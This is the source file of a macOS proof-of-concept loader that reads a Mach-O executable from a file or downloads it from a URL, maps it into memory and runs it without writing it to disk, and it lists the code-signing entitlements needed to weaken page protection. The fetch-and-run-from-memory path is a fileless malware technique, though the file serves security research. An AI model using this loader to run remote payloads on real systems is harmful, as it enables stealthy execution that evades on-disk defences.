//
//  main.mm
//  PoC_exec — Proof of concept for in-memory Mach-O executable loading
//
//  Usage:
//    ./poc_exec <path-to-macho-executable> [args...]
//    ./poc_exec http://host/binary [args...]
//
//  This loads a Mach-O executable entirely from memory and executes it
//  in a forked child process, capturing stdout/stderr.
//

#import <Foundation/Foundation.h>
#import <errno.h>
#import <signal.h>
#import <stdio.h>
#import <stdlib.h>
#import <string.h>
#import <sys/select.h>
#import <sys/wait.h>
#import <unistd.h>

#import <mach-o/fat.h>
#import <mach-o/loader.h>

#include "custom_dlfcn.h"

// --- Entitlement note ---
// This binary needs the same entitlements as the dylib PoC:
//   com.apple.security.cs.allow-unsigned-executable-memory
//   com.apple.security.cs.disable-executable-page-protection

typedef int (*macho_main_fn)(int, const char **, const char **, const char **);

// ============================================================
// Fat binary slice extraction
// ============================================================
static const uint8_t *extract_native_slice(const uint8_t *data, size_t len,
                                           size_t *slice_len) {
  if (len < sizeof(struct fat_header))
    return NULL;

  uint32_t magic = *(const uint32_t *)data;
  bool is_fat = (magic == FAT_MAGIC || magic == FAT_CIGAM ||
                 magic == FAT_MAGIC_64 || magic == FAT_CIGAM_64);
  if (!is_fat)
    return NULL;

  bool needs_swap = (magic == FAT_CIGAM || magic == FAT_CIGAM_64);
  bool is_64 = (magic == FAT_MAGIC_64 || magic == FAT_CIGAM_64);

  const struct fat_header *fh = (const struct fat_header *)data;
  uint32_t nfat_arch = needs_swap ? OSSwapInt32(fh->nfat_arch) : fh->nfat_arch;

#if defined(__arm64__) || defined(__aarch64__)
  cpu_type_t native_cpu = CPU_TYPE_ARM64;
  const char *arch_name = "arm64";
#elif defined(__x86_64__)
  cpu_type_t native_cpu = CPU_TYPE_X86_64;
  const char *arch_name = "x86_64";
#else
  return NULL;
#endif

  const uint8_t *cursor = data + sizeof(struct fat_header);

  for (uint32_t i = 0; i < nfat_arch; i++) {
    cpu_type_t cputype;
    uint64_t offset, size;

    if (is_64) {
      const struct fat_arch_64 *fa = (const struct fat_arch_64 *)cursor;
      cputype = needs_swap ? (cpu_type_t)OSSwapInt32(fa->cputype) : fa->cputype;
      offset = needs_swap ? OSSwapInt64(fa->offset) : fa->offset;
      size = needs_swap ? OSSwapInt64(fa->size) : fa->size;
      cursor += sizeof(struct fat_arch_64);
    } else {
      const struct fat_arch *fa = (const struct fat_arch *)cursor;
      cputype = needs_swap ? (cpu_type_t)OSSwapInt32(fa->cputype) : fa->cputype;
      offset = needs_swap ? OSSwapInt32(fa->offset) : fa->offset;
      size = needs_swap ? OSSwapInt32(fa->size) : fa->size;
      cursor += sizeof(struct fat_arch);
    }

    if (cputype == native_cpu) {
      if (offset + size > len)
        return NULL;
      printf(
          "[+] Fat binary: extracted %s slice at offset 0x%llx, size 0x%llx\n",
          arch_name, (unsigned long long)offset, (unsigned long long)size);
      *slice_len = (size_t)size;
      return data + offset;
    }
  }

  printf("[-] Fat binary: no %s slice found\n", arch_name);
  return NULL;
}

// ============================================================
// Identify Mach-O type
// ============================================================
static const char *macho_filetype_name(uint32_t filetype) {
  switch (filetype) {
  case MH_EXECUTE:
    return "MH_EXECUTE";
  case MH_DYLIB:
    return "MH_DYLIB";
  case MH_BUNDLE:
    return "MH_BUNDLE";
  case MH_DYLINKER:
    return "MH_DYLINKER";
  case MH_OBJECT:
    return "MH_OBJECT";
  default:
    return "unknown";
  }
}

// ============================================================
// Mode 1: Forked execution (safe — agent-style)
// ============================================================
static int exec_forked(const uint8_t *macho_bytes, size_t macho_len, int argc,
                       const char **argv) {
  printf("[*] Mode: forked execution (child process)\n");

  int pipe_out[2], pipe_err[2];
  if (pipe(pipe_out) != 0 || pipe(pipe_err) != 0) {
    printf("[-] pipe() failed\n");
    return -1;
  }

  pid_t pid = fork();

  if (pid < 0) {
    printf("[-] fork() failed\n");
    return -1;
  }

  if (pid == 0) {
    // ===== CHILD =====
    dup2(pipe_out[1], STDOUT_FILENO);
    dup2(pipe_err[1], STDERR_FILENO);
    close(pipe_out[0]);
    close(pipe_err[0]);
    close(pipe_out[1]);
    close(pipe_err[1]);

    for (int sig = 1; sig < NSIG; sig++)
      signal(sig, SIG_DFL);

    void *handle = custom_dlopen_executable_from_memory((void *)macho_bytes,
                                                        (int)macho_len);
    if (!handle) {
      fprintf(stderr, "[-] custom_dlopen_executable_from_memory failed: %s\n",
              custom_dlerror());
      _exit(127);
    }

    void *entry = custom_dlget_entry(handle);
    if (!entry) {
      fprintf(stderr, "[-] custom_dlget_entry failed: %s\n", custom_dlerror());
      custom_dlclose(handle);
      _exit(127);
    }

    extern char **environ;
    const char *apple[] = {"executable_path=in-memory", NULL};

    macho_main_fn entry_fn = (macho_main_fn)entry;
    int ret = entry_fn(argc, argv, (const char **)environ, apple);

    custom_dlclose(handle);
    _exit(ret);
  }

  // ===== PARENT =====
  close(pipe_out[1]);
  close(pipe_err[1]);

  // Read stdout/stderr with select
  char buf[4096];
  int nfds = (pipe_out[0] > pipe_err[0] ? pipe_out[0] : pipe_err[0]) + 1;
  bool out_open = true, err_open = true;

  printf("\n--- child output begin ---\n");
  while (out_open || err_open) {
    fd_set fds;
    FD_ZERO(&fds);
    if (out_open)
      FD_SET(pipe_out[0], &fds);
    if (err_open)
      FD_SET(pipe_err[0], &fds);

    int ready = select(nfds, &fds, NULL, NULL, NULL);
    if (ready < 0) {
      if (errno == EINTR)
        continue;
      break;
    }

    if (out_open && FD_ISSET(pipe_out[0], &fds)) {
      ssize_t n = read(pipe_out[0], buf, sizeof(buf) - 1);
      if (n <= 0) {
        out_open = false;
      } else {
        buf[n] = '\0';
        printf("%s", buf);
      }
    }
    if (err_open && FD_ISSET(pipe_err[0], &fds)) {
      ssize_t n = read(pipe_err[0], buf, sizeof(buf) - 1);
      if (n <= 0) {
        err_open = false;
      } else {
        buf[n] = '\0';
        fprintf(stderr, "%s", buf);
      }
    }
  }
  printf("--- child output end ---\n\n");

  close(pipe_out[0]);
  close(pipe_err[0]);

  int status = 0;
  waitpid(pid, &status, 0);

  if (WIFEXITED(status)) {
    int code = WEXITSTATUS(status);
    printf("[+] Child exited with code: %d\n", code);
    return code;
  } else if (WIFSIGNALED(status)) {
    int sig = WTERMSIG(status);
    printf("[-] Child killed by signal: %d\n", sig);
    return 128 + sig;
  }
  return -1;
}

// ============================================================
// Mode 2: In-process execution (direct call — for testing)
// ============================================================
static int exec_inprocess(const uint8_t *macho_bytes, size_t macho_len,
                          int argc, const char **argv) {
  printf("[*] Mode: in-process execution (direct call)\n");
  printf("[!] Warning: if the binary calls exit(), this process will "
         "terminate.\n\n");

  void *handle =
      custom_dlopen_executable_from_memory((void *)macho_bytes, (int)macho_len);
  if (!handle) {
    printf("[-] custom_dlopen_executable_from_memory failed: %s\n",
           custom_dlerror());
    return -1;
  }
  printf("[+] Executable loaded and linked at handle: %p\n", handle);

  void *entry = custom_dlget_entry(handle);
  if (!entry) {
    printf("[-] custom_dlget_entry failed: %s\n", custom_dlerror());
    custom_dlclose(handle);
    return -1;
  }
  printf("[+] Entry point found at: %p\n", entry);

  extern char **environ;
  const char *apple[] = {"executable_path=in-memory", NULL};

  printf("[*] Calling entry point...\n\n");
  macho_main_fn entry_fn = (macho_main_fn)entry;
  int ret = entry_fn(argc, argv, (const char **)environ, apple);

  printf("\n[+] Entry point returned: %d\n", ret);

  custom_dlclose(handle);
  return ret;
}

// ============================================================
// Main
// ============================================================
int main(int argc, const char *argv[]) {

  if (argc < 2) {
    printf("macOS In-Memory Executable Loader PoC\n\n");
    printf(
        "Usage: %s [--inprocess] <path-or-url> [args for loaded binary...]\n\n",
        argv[0]);
    printf("  --inprocess   Run in-process instead of forked (unsafe, for "
           "debugging)\n");
    printf("\nNote: payload must be a Mach-O executable compiled with "
           "-Wl,-no_fixup_chains\n");
    return 1;
  }

  printf("\nmacOS In-Memory Executable Loader PoC\n");
  printf("=====================================\n\n");

  // Parse --inprocess flag
  bool inprocess = false;
  int arg_start = 1;
  if (strcmp(argv[1], "--inprocess") == 0) {
    inprocess = true;
    arg_start = 2;
    if (argc < 3) {
      printf("ERROR: --inprocess requires a path/url argument\n");
      return 1;
    }
  }

  const char *target = argv[arg_start];

  // Collect args to pass to the loaded binary
  int child_argc = argc - arg_start;
  const char **child_argv = &argv[arg_start];

  // Load payload into memory
  NSData *payload = nil;

  @autoreleasepool {
    if (strncmp(target, "http", 4) == 0) {
      printf("[+] Downloading from URL: %s\n", target);
      NSURL *url = [NSURL URLWithString:[NSString stringWithUTF8String:target]];
      payload = [NSData dataWithContentsOfURL:url];
    } else {
      printf("[+] Loading from file: %s\n", target);
      NSString *path = [NSString stringWithUTF8String:target];
      payload = [NSData dataWithContentsOfFile:path];
    }

    if (!payload || payload.length == 0) {
      printf("[-] Failed to read payload\n");
      return 1;
    }

    printf("[+] Payload in memory: %lu bytes\n", (unsigned long)payload.length);

    // Check if it's a fat binary and extract the right slice
    const uint8_t *macho_bytes = (const uint8_t *)payload.bytes;
    size_t macho_len = payload.length;

    size_t slice_len = 0;
    const uint8_t *slice =
        extract_native_slice(macho_bytes, macho_len, &slice_len);
    if (slice) {
      macho_bytes = slice;
      macho_len = slice_len;
    }

    // Validate it's a Mach-O
    if (macho_len < sizeof(struct mach_header_64)) {
      printf("[-] Payload too small for Mach-O header\n");
      return 1;
    }

    const struct mach_header_64 *mh =
        (const struct mach_header_64 *)macho_bytes;
    if (mh->magic != MH_MAGIC_64 && mh->magic != MH_MAGIC) {
      printf("[-] Not a valid Mach-O binary (magic: 0x%x)\n", mh->magic);
      return 1;
    }

    printf("[+] Mach-O type: %s (0x%x)\n", macho_filetype_name(mh->filetype),
           mh->filetype);
    printf("[+] Flags: 0x%x%s\n", mh->flags,
           (mh->flags & MH_PIE) ? " (PIE)" : " (non-PIE)");
    printf("[+] Number of load commands: %u\n\n", mh->ncmds);

    if (mh->filetype != MH_EXECUTE) {
      printf("[!] Warning: payload is not MH_EXECUTE — this PoC is designed "
             "for executables.\n");
      printf("    For dylibs/bundles, use the original PoC.\n\n");
    }

    int ret;
    if (inprocess) {
      ret = exec_inprocess(macho_bytes, macho_len, child_argc, child_argv);
    } else {
      ret = exec_forked(macho_bytes, macho_len, child_argc, child_argv);
    }

    printf("\n[*] PoC finished with result: %d\n", ret);
    return ret;
  }
}
